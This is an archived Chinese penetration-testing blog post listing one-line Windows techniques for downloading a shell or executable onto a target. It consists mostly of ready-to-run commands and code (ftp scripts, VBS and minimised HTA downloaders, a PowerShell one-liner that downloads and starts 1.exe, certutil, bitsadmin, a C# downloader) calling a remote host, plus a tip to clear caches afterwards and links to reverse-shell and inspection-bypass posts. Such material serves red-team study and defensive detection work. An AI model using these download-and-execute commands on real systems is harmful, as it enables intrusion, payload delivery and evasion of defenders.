---
title: 一句话下载姿势总结 | Y4er
author: Y4er
blog_name: Y4er's Blog
blog_url: https://y4er.com/
source_url: https://y4er.com/posts/download-shell
published_at: '2019-05-23'
archived_at: '2026-12-29'
category: 02-redteam-intranet
tags:
- shell
- download
summary: 在上一篇文章中，提到了下载shell的一些姿势，我们这篇文章来深入探究下。
license: 版权归原作者所有
content_hash: sha256:048bca7f3650328a1ac8bf031a9ae8ff00fdb4a9cd2c0a705b4818900431f0ac
---

> **原文标题**：一句话下载姿势总结 | Y4er
> **作者 / 博客**：Y4er（[Y4er's Blog](https://y4er.com/)）
> **原文链接**：<https://y4er.com/posts/download-shell>
> **发布日期**：2019-05-23 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

[← 全部文章](/posts/)

[渗透测试](/categories/%E6%B8%97%E9%80%8F%E6%B5%8B%E8%AF%95/)

# 一句话下载姿势总结

在上一篇文章中，提到了下载shell的一些姿势，我们这篇文章来深入探究下。

Y4er2019年5月23日2 分钟阅读

[#shell](/tags/shell/)[#download](/tags/download/)

文章目录

[ftp](#ftp)[vbs](#vbs)[powershell](#powershell)[certutil](#certutil)[csc](#csc)[hta](#hta)[bitsadmin](#bitsadmin)

在上一篇文章中，提到了下载shell的一些姿势，我们这篇文章来深入探究下。

## ftp

```bash
echo open 192.168.1.1 21> ftp.txt
echo ftp>> ftp.txt
echo bin >> ftp.txt
echo ftp>> ftp.txt
echo GET 1.exe >> ftp.txt
ftp -s:ftp.txt
```

需要搭建ftp服务器，初次使用ftp下载防火墙会弹框拦截，使用前记得要先添加防火墙规则

## vbs

vbs downloader,使用msxml2.xmlhttp和adodb.stream对象

```csharp
Set Post = CreateObject("Msxml2.XMLHTTP")
Set Shell = CreateObject("Wscript.Shell")
Post.Open "GET","http://192.168.1.1/1.exe",0
Post.Send()
Set aGet = CreateObject("ADODB.Stream")
aGet.Mode = 3
aGet.Type = 1
aGet.Open()
aGet.Write(Post.responseBody)
aGet.SaveToFile "C:\test\1.exe",2
```

## powershell

```powershell
powershell (new-object System.Net.WebClient).DownloadFile('http://192.168.1.1/1.exe','C:\test\1.exe');start-process 'C:\test\1.exe'
```

## certutil

保存在当前路径，文件名称同URL

```bash
certutil.exe -urlcache -split -f http://192.168.1.1/1.exe
```

保存在当前路径，指定保存文件名称

```bash
certutil.exe -urlcache -split -f http://192.168.1.1/1.txt 1.php
```

使用downloader默认在缓存目录位置： `%USERPROFILE%\AppData\LocalLow\Microsoft\CryptnetUrlCache\Content`保存下载的文件副本

命令行删除缓存

```bash
certutil.exe -urlcache -split -f http://192.168.1.1/1.exe delete
```

查看缓存项目：

```
certutil.exe -urlcache *
```

## csc

csc.exe是微软.NET Framework 中的C#编译器，Windows系统中默认包含，可在命令行下将cs文件编译成exe

download.cs

```csharp
using System.Net;
namespace downloader
{
    class Program
    {
        static void Main(string[] args)
        {
            WebClient client = new WebClient();
            string URLAddress = @"http://192.168.1.1/1.exe";
            string receivePath = @"C:\test\";
            client.DownloadFile(URLAddress, receivePath + System.IO.Path.GetFileName
        (URLAddress));
        }
    }
}
```

```bash
C:\Windows\Microsoft.NET\Framework\v2.0.50727\csc.exe /out:C:\tes
t\download.exe C:\test\download.cs
```

## hta

添加最小化和自动退出hta程序的功能，执行过程中会最小化hta窗口，下载文件结束后自动退出hta程序

将以下代码保存为hta文件

```html
<html>
<head>
<script>
var Object = new ActiveXObject("MSXML2.XMLHTTP");
Object.open("GET","http://192.168.1.1/1.exe",false);
Object.send();
if (Object.Status == 200)
{
    var Stream = new ActiveXObject("ADODB.Stream");
    Stream.Open();
    Stream.Type = 1;
    Stream.Write(Object.ResponseBody);
    Stream.SaveToFile("C:\\test\\1.exe", 2);
    Stream.Close();
}
window.close();
</script>
<HTA:APPLICATION
WINDOWSTATE = "minimize">
</head>
<body>
</body>
</html>
```

## bitsadmin

bitsadmin是一个命令行工具，可用于创建下载或上传工作和监测其进展情况。xp以后的Windows系统自带

```bash
bitsadmin /transfer n http://192.168.1.1/1.exe  C:\test\update\1.exe
```

**不支持https、ftp协议，php python带的服务器会出错**

---

写在文后，推荐使用powershell或certutil，但是记得清理缓存。

[← 上一篇**Mysql Read Client's File**](/posts/mysql-read-client-file/)

[下一篇 →**MSSQL多种姿势拿shell和提权**](/posts/mssql-getshell/)

Continue reading

## 相关文章

[渗透测试](/categories/%E6%B8%97%E9%80%8F%E6%B5%8B%E8%AF%95/)2022年8月24日1 分钟阅读

## [Tomcat Upgrade Memshell](/posts/tomcat-upgrade-memshell/)

需要加一个Upgrade等于hello的头，并且Connection要为Upgrade。

[#Tomcat](/tags/Tomcat/)[#Java](/tags/Java/)[#shell](/tags/shell/)

[→](/posts/tomcat-upgrade-memshell/)

[渗透测试](/categories/%E6%B8%97%E9%80%8F%E6%B5%8B%E8%AF%95/)2019年8月26日1 分钟阅读

## [Encrypt Reverse Shell](/posts/encrypt-reverse-shell/)

在我们实际的渗透测试过程中，总是有各种各样的流量审查设备挡住我们通往system的道路，尤其是在反弹shell的时候，明文传输的shell总是容易断，那么本文介绍一种利用openssl反弹流量加密的shell来绕过流量审查设备。

[#reverse](/tags/reverse/)[#shell](/tags/shell/)

[→](/posts/encrypt-reverse-shell/)

[渗透测试](/categories/%E6%B8%97%E9%80%8F%E6%B5%8B%E8%AF%95/)2019年7月19日9 分钟阅读

## [渗透测试中弹shell的多种方式及bypass](/posts/reverse-shell-bypass/)

在我们渗透测试的过程中，最常用的就是基于tcp/udp协议反弹一个shell，也就是反向连接。

[#shell](/tags/shell/)

[→](/posts/reverse-shell-bypass/)
